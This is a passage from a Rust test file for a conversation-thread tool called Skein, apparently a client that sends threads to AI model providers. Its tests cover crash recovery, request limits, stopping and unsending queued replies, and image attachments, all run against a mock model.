    waits_for(|| h.state(&name)["waiting"] == json!([]) && h.state(&name)["state"] == "finished");
    assert_eq!((times(&h, &name, "next"), m.asked()), (2, 4));
}

#[test]
fn the_same_words_sent_again_after_a_crash_count_once() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = h.leave(&["-n", "t", "RUN sleep 9"]);
    waits_for(|| h.records(&name).len() > 5);
    let now = h.records(&name).len().to_string();
    assert!(h.more(&name, &now, "and then?").status.success());
    assert_eq!(unsafe { libc::kill(h.worker(&name), libc::SIGKILL) }, 0);
    waits_for(|| !skein::follow::at_work(&h.thread(&name)).unwrap());
    let again = h.more(&name, &now, "and then?");
    assert!(again.status.success(), "{again:?}");
    h.until(&name, "finished");
    assert_eq!(times(&h, &name, "and then?"), 1);
}

#[test]
fn what_was_taken_back_is_whole_and_a_limit_reads_nothing_more() {
    // It asks for a command where only an answer is left, and takes its time.
    let m = Model::new(1, Duration::from_secs(1));
    let h = Home::new(&m);
    let role = json!({"routes": ["mock"], "system_prompt": "Be brief.", "view": {"read": ["."]},
        "limits": {"max_requests": 1}});
    h.write("roles/look.json", &role);
    let name = h.leave(&["-n", "t", "RUN sleep 9"]);
    waits_for(|| m.asked() == 1);
    assert!(h.piped(&["reply", "-d", &name, "explain this"], b"precious").status.success());
    let s = h.until(&name, "stopped");
    assert!(s["detail"].as_str().unwrap().contains("max_requests") && s["waiting"][0]["piped"] == "precious", "{s}");
    let o = h.skein("one", &["unsend", &name]);
    assert_eq!(text(&o.stdout), "explain this\n\nprecious\n");
}

/// A change of model holds the thread for a moment, and nobody would read a note then.
#[test]
fn words_are_not_left_with_somebody_who_reads_none() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = h.leave(&["-n", "t", "hello"]);
    h.until(&name, "finished");
    let held = skein::follow::attend_briefly(&h.thread(&name)).unwrap();
    let o = h.skein("one", &["reply", "-d", &name, "hm"]);
    assert!(!o.status.success() && !h.thread(&name).join("notes").exists(), "{o:?}");
    drop(held);
    assert!(h.skein("one", &["reply", &name, "hm"]).status.success());
}

#[test]
fn a_later_question_that_is_stopped_ends_once() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = h.leave(&["-n", "t", "RUN sleep 1"]);
    waits_for(|| h.records(&name).len() > 4);
    for words in ["RUN sleep 9", "and then?"] {
        assert!(h.skein("one", &["reply", "-d", "--later", &name, words]).status.success());
    }
    waits_for(|| h.state(&name)["waiting"].as_array().unwrap().len() == 1 && h.records(&name).len() > 12);
    assert!(h.skein("one", &["stop", &name]).status.success());
    let s = h.until(&name, "stopped");
    assert_eq!((&s["detail"], &s["waiting"][0]["text"]), (&json!("you stopped it"), &json!("and then?")));
    assert_eq!(h.records(&name).iter().filter(|r| matches!(r, Record::End { .. })).count(), 1);
}

#[test]
fn what_is_said_at_the_moment_the_work_ends_is_not_refused() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let name = h.leave(&["-n", "t", "hello"]);
    h.until(&name, "finished");
    // Work that ends looks once more whether something waits, and reads no notes any more.
    let held = skein::follow::attend_briefly(&h.thread(&name)).unwrap();
    let ends = thread::spawn(move || {
        thread::sleep(Duration::from_millis(400));
        drop(held);
    });
    let o = h.skein("one", &["reply", &name, "and then?"]);
    ends.join().unwrap();
    assert!(o.status.success(), "{o:?}");
    assert_eq!(asked(&m).last().unwrap(), &["hello", "and then?"]);
}

/// The words and the pictures of what was said, as a provider reads them.
fn parts(said: &Value) -> (Vec<&str>, Vec<&str>) {
    let parts = said["content"].as_array().unwrap();
    let words = parts.iter().filter_map(|p| p["text"].as_str());
    (words.collect(), parts.iter().filter_map(|p| p["image_url"]["url"].as_str()).collect())
}

#[test]
fn a_picture_goes_along_and_stays_with_the_thread() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    let put = |name: &str, raw: &[u8]| fs::write(h.0.join("one").join(name), raw).unwrap();
    put("a window.png", b"\x89PNG1");
    // Large enough to be kept beside the log.
    put("large.jpg", &[&b"\xff\xd8\xff"[..], &[0; 90_000]].concat());
    let ask = |pictures: &[&str]| {
        h.skein("one", &[&["ask", "-d", "--after", "0", "-n", "x", "What is off?"], pictures].concat())
    };
    let both = ["-p", "a window.png", "-p", "large.jpg"];
    assert!(ask(&both).status.success() && ask(&both).status.success(), "the same again counts once");
    let o = ask(&["-p", "large.jpg"]);
    assert!(o.status.code() == Some(2) && text(&o.stderr).contains("already a thread called"), "{o:?}");
    h.until("x", "finished");
    assert_eq!(m.asked(), 1);
    // Where it came from may change or go.
    fs::remove_file(h.0.join("one/a window.png")).unwrap();
    fs::remove_file(h.0.join("one/large.jpg")).unwrap();
    assert!(h.skein("one", &["reply", "x", "And now?"]).status.success());
    assert!(h.skein("one", &["fork", "x"]).status.success());
    assert!(h.skein("one", &["reply", "x-2", "In the copy?"]).status.success());
    let large = format!("data:image/jpeg;base64,/9j/{}", "A".repeat(120_000));
    for n in 0..3 {
        let (words, seen) = (m.body(n)["messages"][1].clone(), ["data:image/png;base64,iVBORzE=", large.as_str()]);
        assert_eq!(
            parts(&words),
            (vec!["[picture: a window.png]", "[picture: large.jpg]", "What is off?"], seen.to_vec())
        );
    }
    // Whoever reads events is told of it and not handed all of it.
    let told = h.skein("one", &["show", "-j", "x"]);
    let told = text(&told.stdout);
    assert!(told.contains(r#""pictures":[{"bytes":5,"name":"a window.png"},{"bytes":90003,"name":"large.jpg"}]"#));
    assert!(!told.contains("base64") && told.len() < 20_000, "{told}");
}

#[test]
fn a_picture_that_comes_midway_is_read_before_the_next_step() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    fs::write(h.0.join("one/a.gif"), b"GIF89a").unwrap();
    let name = h.leave(&["RUN sleep 2"]);
    h.until(&name, "working");
    waits_for(|| h.skein("one", &["reply", "-d", &name, "-p", "a.gif", "Not this"]).status.success());
    let waiting = h.state(&name)["waiting"][0].clone();
    assert_eq!(waiting["pictures"], json!([{"name": "a.gif", "bytes": 6}]), "and not all of it");
    let o = h.skein("one", &["unsend", &name]);
    assert!(text(&o.stdout) == "Not this\n" && text(&o.stderr).contains("is not kept: a.gif"), "{o:?}");
    let o = h.skein("one", &["reply", &name, "-p", "a.gif", "Like this"]);
    assert!(o.status.success(), "{o:?}");
    let body = m.body(1);
    let last = body["messages"].as_array().unwrap().last().unwrap();
    assert_eq!(parts(last), (vec!["[picture: a.gif]", "Like this"], vec!["data:image/gif;base64,R0lGODlh"]));
}

#[test]
fn what_is_no_picture_is_refused_and_a_model_that_takes_none_can_go_on() {
    let m = Model::new(1, Duration::ZERO);
    let h = Home::new(&m);
    fs::write(h.0.join("one/a.png"), "only text").unwrap();
    fs::write(h.0.join("one/b.png"), [&b"\x89PNG"[..], &vec![0; 5_000_000]].concat()).unwrap();
    for (file, why) in
        [("a.png", "no PNG, JPEG"), ("b.png", "larger than 5 MB"), ("c.png", "No such file"), (".", "no file")]
    {
        let o = h.skein("one", &["ask", "-p", file, "What is it?"]);
        assert!(o.status.code() == Some(2) && text(&o.stderr).contains(why), "{o:?}");
    }
    assert_eq!((m.asked(), h.skein("one", &["list"]).stdout.len()), (0, 0), "nothing was begun");
    fs::write(h.0.join("one/a.png"), b"\x89PNG1").unwrap();
    // However little of the whole it is.
    assert!(h.skein("one", &["ask", "-n", "x", "-p", "a.png", &"word ".repeat(40_000)]).status.success());
    assert!(h.skein("one", &["shorten", "x"]).status.success());
    assert!(h.skein("one", &["reply", "x", "Go on"]).status.success());
    let body = m.body(1);
    let first = body["messages"][1]["content"].as_str().unwrap();
    assert!(first.contains("from Skein") && first.ends_with("to make room: a.png]"), "{}", &first[first.len() - 200..]);
    assert_eq!(h.skein("one", &["shorten", "x"]).status.code(), Some(1), "there is nothing more to leave out");
}
